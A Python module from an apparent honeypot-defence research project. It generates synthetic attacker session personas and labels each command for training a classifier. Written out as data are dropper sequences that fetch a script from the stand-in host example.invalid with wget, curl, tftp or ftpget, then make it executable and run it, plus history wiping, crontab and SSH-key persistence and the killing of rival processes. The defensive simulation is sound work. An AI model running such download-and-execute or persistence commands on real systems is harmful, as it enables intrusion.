"""Phase 13A (D-141, D-149, spec §10.1): synthetic persona families, catalogue ``cdp-personas-v1``.

Ten parameterised generators (F1-F10). One instance is a deterministic function of (family, instance
seed, timing range): command order within stages, optional steps, timing, downloader lists,
classification noise and branch metadata. Everything is synthetic and benign: every host is the reserved
``example.invalid``, nothing is executed, and every snapshot text is Phase 7 ``build_full_session`` of the
cumulative non-empty commands (a ``section0-v1`` fixed point; a test checks it). No dataset, TEST
partition or annotation material is read (D-149).

Timing respects the Cowrie limits of D-135: every gap is at most 175 s (idle close at 180 s) and an
instance ends by 1,190 s (hard limit 1,200 s after login); generated steps beyond that are dropped.

Classification here is the **scripted** development mode (spec §10.3): synthetic results with noise,
derived from a small command-to-label table. Final runs use the router cache (D-148, M3), which
classifies the same snapshot texts through the project router; the scripted labels are then unused.

``branches`` records each instance's branch points (for example the dropper's ordered downloader list).
The open-loop environment E0 renders only the default path; the closed-loop reaction layer (M3) reads
the branch points, never the reward or the controller outcome.
"""
from __future__ import annotations

import hashlib
import random
from dataclasses import dataclass, field
from pathlib import Path
from typing import Dict, List, Optional, Sequence, Tuple

from ai_core.observations.features import LABELS
from ai_core.rl.reward_scenarios import RewardScriptStep
from ai_core.rl.scenarios import FAILED, RULE_UNCERTAIN, Scenario, ScriptedClassification
from ai_core.sessions.fullsession import build_full_session

from .canonical import sha256_json

CATALOGUE_ID = "cdp-personas-v1"
HOST = "example.invalid"
MAX_GAP_S = 175.0          # D-135: idle close after 180 s without input
MAX_ELAPSED_S = 1190.0     # D-135: hard limit 1,200 s after login
FAMILIES: Dict[str, str] = {
    "F1": "recon_bot", "F2": "dropper_bot", "F3": "miner_impact_bot", "F4": "interactive_recon",
    "F5": "interactive_persistence", "F6": "repeat_farmer", "F7": "long_dwell", "F8": "classifier_outage",
    "F9": "safety_trigger", "F10": "hybrid_human_dropper"}
DOWNLOADERS = ("wget", "curl", "tftp", "ftpget")
DISCOVERY = ("uname -a", "whoami", "id", "hostname", "cat /proc/cpuinfo", "nproc", "lscpu", "free -m", "uptime",
             "w", "last", "df -h", "cat /etc/os-release", "ls -la", "ps aux", "cat /etc/passwd", "dmesg")
INTERACTIVE = ("w", "uptime", "last", "ls -la", "cat /etc/passwd", "df -h", "ps aux", "cat /etc/os-release",
               "hostname", "id")
PAYLOADS = ("a.sh", "bins.sh", "run.sh", "up.sh", "x86.sh")
RULE_LABELS = ("Defense Evasion", "Discovery", "Execution", "Persistence")       # what the rule engine can emit
NOISE = {"drop": 0.10, "spurious": 0.05}
TIMING = {   # per-step delay ranges in seconds before the timing scale
    "F1": (0.5, 2.5), "F2": (0.5, 2.0), "F3": (0.5, 3.0), "F4": (8.0, 90.0), "F5": (10.0, 80.0),
    "F6": (15.0, 45.0), "F7": (60.0, 170.0), "F8": (1.0, 6.0), "F9": (1.0, 3.0), "F10": (8.0, 90.0)}


def fetch_command(downloader: str, name: str) -> str:
    return {"wget": f"wget http://{HOST}/{name}", "curl": f"curl -O http://{HOST}/{name}",
            "tftp": f"tftp -g -r {name} {HOST}", "ftpget": f"ftpget {HOST} {name} {name}"}[downloader]


def command_labels(command: str) -> Tuple[str, ...]:
    """Synthetic scripted labels for one command (development classification only)."""
    c, first = command.strip(), command.strip().split(" ")[0]
    out = set()
    if first in ("uname", "whoami", "id", "hostname", "nproc", "lscpu", "free", "uptime", "w", "last", "df", "ls",
                 "ps", "dmesg", "top") or c.startswith(("cat /proc", "cat /etc/os-release", "cat /etc/passwd")):
        out.add("Discovery")
    if first in DOWNLOADERS or first in ("chmod", "nohup") or c.startswith("./"):
        out.add("Execution")
    if c.startswith(("rm -rf", "history -c", "unset HISTFILE")):
        out.add("Defense Evasion")
    if first in ("crontab", "passwd") or "authorized_keys" in c or c.startswith("mkdir -p ~/.ssh"):
        out.add("Persistence")
    if first in ("pkill", "kill", "killall"):
        out.add("Impact")
    if c.startswith("echo hello"):
        out.add("Other")
    return tuple(l for l in LABELS if l in out)


@dataclass(frozen=True)
class PersonaInstance:
    family: str
    seed: int
    split: str
    timing_scale: float
    scenario: Scenario
    branches: dict = field(default_factory=dict)
    content_sha256: str = ""
    harmless_until: int = 1             # scripted development classification only (not part of the content hash)
    step_kinds: tuple = ()              # scripted classification kind per default-path step


@dataclass
class _Plan:
    steps: List[Tuple[float, Tuple[str, ...], str]] = field(default_factory=list)   # (delay, added, kind)
    trigger: Optional[int] = None
    branches: dict = field(default_factory=dict)

    def add(self, rng: random.Random, family: str, commands: Sequence[str], kind: str = "model") -> None:
        lo, hi = TIMING[family]
        self.steps.append((rng.uniform(lo, hi), tuple(commands), kind))


def _chunks(rng: random.Random, items: Sequence[str], lo: int, hi: int) -> List[List[str]]:
    items, out = list(items), []
    while items:
        k = min(len(items), rng.randint(lo, hi))
        out.append(items[:k])
        items = items[k:]
    return out


def _recon(rng, plan, fam, pool, n_lo, n_hi, per_lo, per_hi):
    cmds = rng.sample(list(pool), rng.randint(n_lo, n_hi))
    for chunk in _chunks(rng, cmds, per_lo, per_hi):
        plan.add(rng, fam, chunk)


def _dropper(rng, plan, fam):
    downloaders = rng.sample(DOWNLOADERS, rng.randint(2, 4))
    name = rng.choice(PAYLOADS)
    plan.add(rng, fam, rng.choice((["cd /tmp", "uname -a"], ["cd /tmp"], ["uname -a", "cd /var/tmp"])))
    plan.branches.update(downloaders=downloaders, fetch_step=len(plan.steps), payload=name)
    plan.add(rng, fam, [fetch_command(downloaders[0], name), f"chmod +x {name}"])
    run = [f"./{name}"] + (["rm -rf " + name] if rng.random() < 0.7 else [])
    plan.add(rng, fam, run)


def _generate_plan(family: str, rng: random.Random) -> _Plan:  # noqa: C901 - one branch per family
    plan = _Plan()
    if family == "F1":
        _recon(rng, plan, family, DISCOVERY, 4, 9, 1, 3)
    elif family in ("F2", "F10"):
        _dropper(rng, plan, family)
    elif family == "F3":
        plan.add(rng, family, rng.sample(["nproc", "free -m", "cat /proc/meminfo", "lscpu"], rng.randint(2, 3)))
        plan.add(rng, family, ["top -bn1", rng.choice(["pkill -f miner", "kill -9 4242", "killall -9 worker"])])
        dl = rng.choice(DOWNLOADERS)
        plan.branches.update(downloaders=[dl], fetch_step=len(plan.steps), payload="worker")
        plan.add(rng, family, [fetch_command(dl, "worker"), "chmod +x worker"])
        plan.add(rng, family, [rng.choice(["./worker --threads 2", "nohup ./worker"])])
    elif family == "F4":
        _recon(rng, plan, family, INTERACTIVE, 4, 9, 1, 2)
    elif family == "F5":
        plan.add(rng, family, ["whoami"])
        if rng.random() < 0.7:
            plan.add(rng, family, ["ls -la", "cat /etc/passwd"])
        plan.add(rng, family, ["crontab -l", "crontab -e"])
        plan.add(rng, family, rng.choice((["mkdir -p ~/.ssh", "cat ~/.ssh/authorized_keys"],
                                          ["cat ~/.ssh/authorized_keys"])))
        if rng.random() < 0.6:
            plan.add(rng, family, ["passwd"])
    elif family == "F6":
        pair = rng.choice((("uname -a", "id"), ("cat /proc/cpuinfo",), ("whoami", "uname -a")))
        for _ in range(rng.randint(6, 16)):
            plan.add(rng, family, pair)
    elif family == "F7":
        for c in rng.sample(list(INTERACTIVE), rng.randint(4, 7)):
            plan.add(rng, family, [c])
    elif family == "F8":
        cmds = rng.sample(list(DISCOVERY), rng.randint(4, 7)) + rng.choice(([], [fetch_command("wget", "x.sh")]))
        n_unclassified = rng.randint(1, 2)                    # unclassified start, then rule/uncertain/failed
        for i, chunk in enumerate(_chunks(rng, cmds, 1, 2)):
            kind = "none" if i < n_unclassified else rng.choice(("rule", "rule", "rule_uncertain", "failed", "model"))
            plan.add(rng, family, chunk, kind)
    elif family == "F9":
        plan.add(rng, family, ["cd /tmp", "uname -a"])
        dl = rng.choice(DOWNLOADERS)
        plan.branches.update(downloaders=[dl], fetch_step=1, payload="bot.sh")
        plan.add(rng, family, [fetch_command(dl, "bot.sh")])
        plan.add(rng, family, ["chmod +x bot.sh", "./bot.sh"])
        plan.add(rng, family, ["crontab -e", "history -c"])
        plan.trigger = rng.choice((2, 3))                     # scripted trigger (D-124); never the first snapshot
    else:
        raise ValueError(f"unknown family {family!r}")
    if rng.random() < 0.85:
        plan.add(rng, family, ["exit"])
    return plan


def classification_spec(rng: random.Random, kind: str, labels: Sequence[str], t: int,
                        harmless_until: int) -> Optional[ScriptedClassification]:
    if kind == "none":
        return None
    if kind == "failed":
        return FAILED
    if kind == "rule_uncertain":
        return RULE_UNCERTAIN
    if kind == "rule":
        rl = tuple(l for l in RULE_LABELS if l in labels)
        return ScriptedClassification("rule", labels=rl) if rl else RULE_UNCERTAIN
    scores = {}
    for label in LABELS:
        if label == "Harmless":
            scores[label] = rng.uniform(0.55, 0.95) if t < harmless_until else rng.uniform(0.05, 0.45)
        elif label in labels:
            scores[label] = rng.uniform(0.2, 0.45) if rng.random() < NOISE["drop"] else rng.uniform(0.55, 0.97)
        else:
            scores[label] = rng.uniform(0.5, 0.7) if rng.random() < NOISE["spurious"] else rng.uniform(0.01, 0.2)
    return ScriptedClassification("model", {k: round(v, 3) for k, v in scores.items()})


def generate(family: str, seed: int, *, split: str, timing_range: Tuple[float, float]) -> PersonaInstance:
    if family not in FAMILIES:
        raise ValueError(f"unknown family {family!r}")
    if not isinstance(seed, int) or isinstance(seed, bool) or seed < 0:
        raise ValueError("seed must be an int >= 0")
    lo, hi = timing_range
    rng = random.Random(f"{CATALOGUE_ID}:{family}:{seed}")
    scale = rng.uniform(lo, hi)
    plan = _generate_plan(family, rng)
    harmless_until = rng.randint(1, 3)
    steps, cumulative, elapsed, labels = [], (), 0.0, set()
    for i, (delay, added, kind) in enumerate(plan.steps):
        gap = min(delay * scale, MAX_GAP_S)
        if elapsed + gap > MAX_ELAPSED_S:
            break
        elapsed = round(elapsed + gap, 3)
        cumulative = cumulative + added
        for c in added:
            labels.update(command_labels(c))
        cls = classification_spec(rng, kind, sorted(labels), i, harmless_until)
        steps.append(RewardScriptStep(elapsed_s=elapsed, command_count=len(cumulative),
                                      full_session=build_full_session(cumulative), classification=cls,
                                      test_reward=0.0, commands=cumulative, safety_trigger=(i == plan.trigger)))
    name = f"{family}-{seed:016x}"
    scenario = Scenario(name, FAMILIES[family], tuple(steps))
    content = {"catalogue": CATALOGUE_ID, "family": family, "branches": plan.branches,
               "steps": [{"elapsed_s": s.elapsed_s, "commands": list(s.commands), "safety_trigger": s.safety_trigger,
                          "classification": None if s.classification is None else
                          {"kind": s.classification.kind, "scores": dict(sorted(s.classification.scores.items())),
                           "labels": list(s.classification.labels)}} for s in steps]}
    return PersonaInstance(family, seed, split, round(scale, 6), scenario, dict(plan.branches), sha256_json(content),
                           harmless_until, tuple(k for _, _, k in plan.steps[:len(steps)]))


def catalogue_description() -> dict:
    """What identifies the generator catalogue; its hash goes into every manifest."""
    return {"id": CATALOGUE_ID, "families": FAMILIES, "host": HOST, "downloaders": list(DOWNLOADERS),
            "discovery": list(DISCOVERY), "interactive": list(INTERACTIVE), "payloads": list(PAYLOADS),
            "timing": {k: list(v) for k, v in TIMING.items()}, "noise": NOISE, "rule_labels": list(RULE_LABELS),
            "limits": {"max_gap_s": MAX_GAP_S, "max_elapsed_s": MAX_ELAPSED_S}}


def catalogue_sha256() -> str:
    """Hash of the catalogue description plus this module's source, so any generator change shows."""
    return sha256_json({"description": catalogue_description(),
                        "source_sha256": hashlib.sha256(Path(__file__).read_bytes()).hexdigest()})
